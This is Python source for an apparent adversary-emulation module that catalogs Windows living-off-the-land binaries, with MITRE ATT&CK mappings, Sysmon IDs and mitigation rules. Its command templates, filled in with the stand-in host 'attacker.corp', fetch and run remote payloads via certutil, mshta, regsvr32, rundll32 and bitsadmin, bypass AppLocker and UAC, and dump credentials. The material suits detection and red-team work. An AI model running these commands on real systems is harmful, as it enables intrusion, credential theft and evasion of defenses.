"""
NetSpecter Living-off-the-Land Binaries and Scripts (LOLBAS) Attack Matrix Engine.
Maintains an extensive catalog of trusted, digitally-signed Microsoft binaries
capable of proxy execution, ingress file download, UAC bypass, and defense evasion.
Maps commands to MITRE ATT&CK techniques, Sysmon telemetry IDs, and WDAC block rules.
"""

from __future__ import annotations

from typing import Any

from netspecter.evasion.models import LolbasCategory, LolbasVector

RAW_LOLBAS_CATALOG: list[dict[str, Any]] = [
    {
        "binary_name": "certutil.exe",
        "category": LolbasCategory.DOWNLOAD,
        "full_path": "C:\\Windows\\System32\\certutil.exe",
        "syntax_template": "certutil.exe -urlcache -split -f {PAYLOAD_URL} {OUTPUT_FILE}",
        "mitre_technique": "T1105: Ingress Tool Transfer",
        "mitre_tactic": "Command and Control",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 11, 22],
        "mitigation_rule": "Block certutil network connections or restrict usage to PKI administrators via WDAC.",
    },
    {
        "binary_name": "certutil.exe",
        "category": LolbasCategory.ENCODE_DECODE,
        "full_path": "C:\\Windows\\System32\\certutil.exe",
        "syntax_template": "certutil.exe -decode {INPUT_FILE} {OUTPUT_FILE}",
        "mitre_technique": "T1140: Deobfuscate/Decode Files",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 11],
        "mitigation_rule": "Audit certutil command line execution for -decode and -encode flags.",
    },
    {
        "binary_name": "mshta.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\System32\\mshta.exe",
        "syntax_template": "mshta.exe {PAYLOAD_URL}",
        "mitre_technique": "T1218.005: Mshta",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 3, 22],
        "mitigation_rule": "Block mshta.exe from executing scripts or communicating with external networks using AppLocker.",
    },
    {
        "binary_name": "regsvr32.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\System32\\regsvr32.exe",
        "syntax_template": "regsvr32.exe /s /n /u /i:{PAYLOAD_URL} scrobj.dll",
        "mitre_technique": "T1218.010: Regsvr32 (Squiblydoo)",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 3, 7],
        "mitigation_rule": "Enforce WDAC Microsoft Recommended Block Rules for regsvr32 loading remote scriptlets.",
    },
    {
        "binary_name": "rundll32.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\System32\\rundll32.exe",
        "syntax_template": 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write();GetObject("script:{PAYLOAD_URL}")',
        "mitre_technique": "T1218.011: Rundll32",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 7],
        "mitigation_rule": "Block protocol handlers (javascript:, vbscript:) under rundll32.exe via ASR rules.",
    },
    {
        "binary_name": "cmstp.exe",
        "category": LolbasCategory.UAC_BYPASS,
        "full_path": "C:\\Windows\\System32\\cmstp.exe",
        "syntax_template": "cmstp.exe /ni /s {OUTPUT_FILE}.inf",
        "mitre_technique": "T1218.003: CMSTP",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 13],
        "mitigation_rule": "Block cmstp.exe execution if VPN provisioning is managed by central MDM.",
    },
    {
        "binary_name": "installutil.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe",
        "syntax_template": "InstallUtil.exe /logfile= /logtoconsole=false /u {OUTPUT_FILE}.dll",
        "mitre_technique": "T1218.004: InstallUtil",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 7],
        "mitigation_rule": "Add InstallUtil.exe to AppLocker executable deny rules.",
    },
    {
        "binary_name": "msbuild.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe",
        "syntax_template": "MSBuild.exe {OUTPUT_FILE}.csproj",
        "mitre_technique": "T1127.001: MSBuild",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 7],
        "mitigation_rule": "Restrict MSBuild to developer workstations; deny on general user endpoints.",
    },
    {
        "binary_name": "wmic.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\System32\\wbem\\WMIC.exe",
        "syntax_template": 'wmic.exe os get /format:"{PAYLOAD_URL}"',
        "mitre_technique": "T1220: XSL Script Processing",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 22],
        "mitigation_rule": "Disable WMIC feature on Windows 11 (deprecated) or block XSL format redirection.",
    },
    {
        "binary_name": "bitsadmin.exe",
        "category": LolbasCategory.DOWNLOAD,
        "full_path": "C:\\Windows\\System32\\bitsadmin.exe",
        "syntax_template": "bitsadmin.exe /transfer netjob /download /priority high {PAYLOAD_URL} {OUTPUT_FILE}",
        "mitre_technique": "T1197: BITS Jobs",
        "mitre_tactic": "Persistence",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 11],
        "mitigation_rule": "Monitor BITS job creation events via Microsoft-Windows-Bits-Client/Operational log.",
    },
    {
        "binary_name": "pcalua.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\System32\\pcalua.exe",
        "syntax_template": "pcalua.exe -a {OUTPUT_FILE}",
        "mitre_technique": "T1202: Indirect Command Execution",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1],
        "mitigation_rule": "Audit Program Compatibility Assistant (pcalua.exe) executions launching non-whitelisted binaries.",
    },
    {
        "binary_name": "forfiles.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\System32\\forfiles.exe",
        "syntax_template": 'forfiles.exe /p c:\\windows\\system32 /m notepad.exe /c "{OUTPUT_FILE}"',
        "mitre_technique": "T1202: Indirect Command Execution",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1],
        "mitigation_rule": "Audit command line arguments of forfiles invoking external shell commands.",
    },
    {
        "binary_name": "diskshadow.exe",
        "category": LolbasCategory.CREDENTIAL_DUMP,
        "full_path": "C:\\Windows\\System32\\diskshadow.exe",
        "syntax_template": "diskshadow.exe /s {OUTPUT_FILE}.txt",
        "mitre_technique": "T1003.003: Lsass Memory & Volume Shadow Copy",
        "mitre_tactic": "Credential Access",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 11],
        "mitigation_rule": "Restrict VSS administration rights to Domain Admins and monitor diskshadow.exe script execution.",
    },
    {
        "binary_name": "hh.exe",
        "category": LolbasCategory.EXECUTE,
        "full_path": "C:\\Windows\\hh.exe",
        "syntax_template": "hh.exe {PAYLOAD_URL}",
        "mitre_technique": "T1218.001: Compiled HTML File",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": False,
        "sysmon_event_ids": [1, 3],
        "mitigation_rule": "Block compiled HTML Help file downloads and disallow hh.exe network connections.",
    },
    {
        "binary_name": "explorer.exe",
        "category": LolbasCategory.LATERAL_MOVEMENT,
        "full_path": "C:\\Windows\\explorer.exe",
        "syntax_template": 'explorer.exe /root,"{OUTPUT_FILE}"',
        "mitre_technique": "T1055.012: Parent PID Spoofing",
        "mitre_tactic": "Defense Evasion",
        "evades_applocker": True,
        "evades_defender_atp": True,
        "sysmon_event_ids": [1],
        "mitigation_rule": "Correlate Explorer parent process ID with desktop logon sessions.",
    },
]


class LolbasEngine:
    """Enterprise Living-off-the-Land simulation and telemetry evaluation engine."""

    def __init__(self) -> None:
        self.catalog = list(RAW_LOLBAS_CATALOG)

    def get_all_vectors(
        self,
        payload_url: str = "http://attacker.corp/payload.dll",
        output_file: str = "C:\\Windows\\Temp\\update.dat",
    ) -> list[LolbasVector]:
        """Resolves all catalog vectors with specific payload endpoints."""
        vectors: list[LolbasVector] = []
        for raw in self.catalog:
            cmd = (
                raw["syntax_template"]
                .replace("{PAYLOAD_URL}", payload_url)
                .replace("{OUTPUT_FILE}", output_file)
            )
            vectors.append(
                LolbasVector(
                    binary_name=raw["binary_name"],
                    category=raw["category"],
                    full_path=raw["full_path"],
                    command_syntax=cmd,
                    simulated_payload_url=payload_url,
                    mitre_technique=raw["mitre_technique"],
                    mitre_tactic=raw["mitre_tactic"],
                    evades_applocker=raw["evades_applocker"],
                    evades_defender_atp=raw["evades_defender_atp"],
                    sysmon_event_ids=raw["sysmon_event_ids"],
                    mitigation_rule=raw["mitigation_rule"],
                )
            )
        return vectors

    def filter_by_category(self, category: LolbasCategory) -> list[LolbasVector]:
        """Filters vectors matching target operational category."""
        return [v for v in self.get_all_vectors() if v.category == category]

    def get_applocker_bypasses(self) -> list[LolbasVector]:
        """Retrieves signed binaries capable of bypassing standard AppLocker default rules."""
        return [v for v in self.get_all_vectors() if v.evades_applocker]
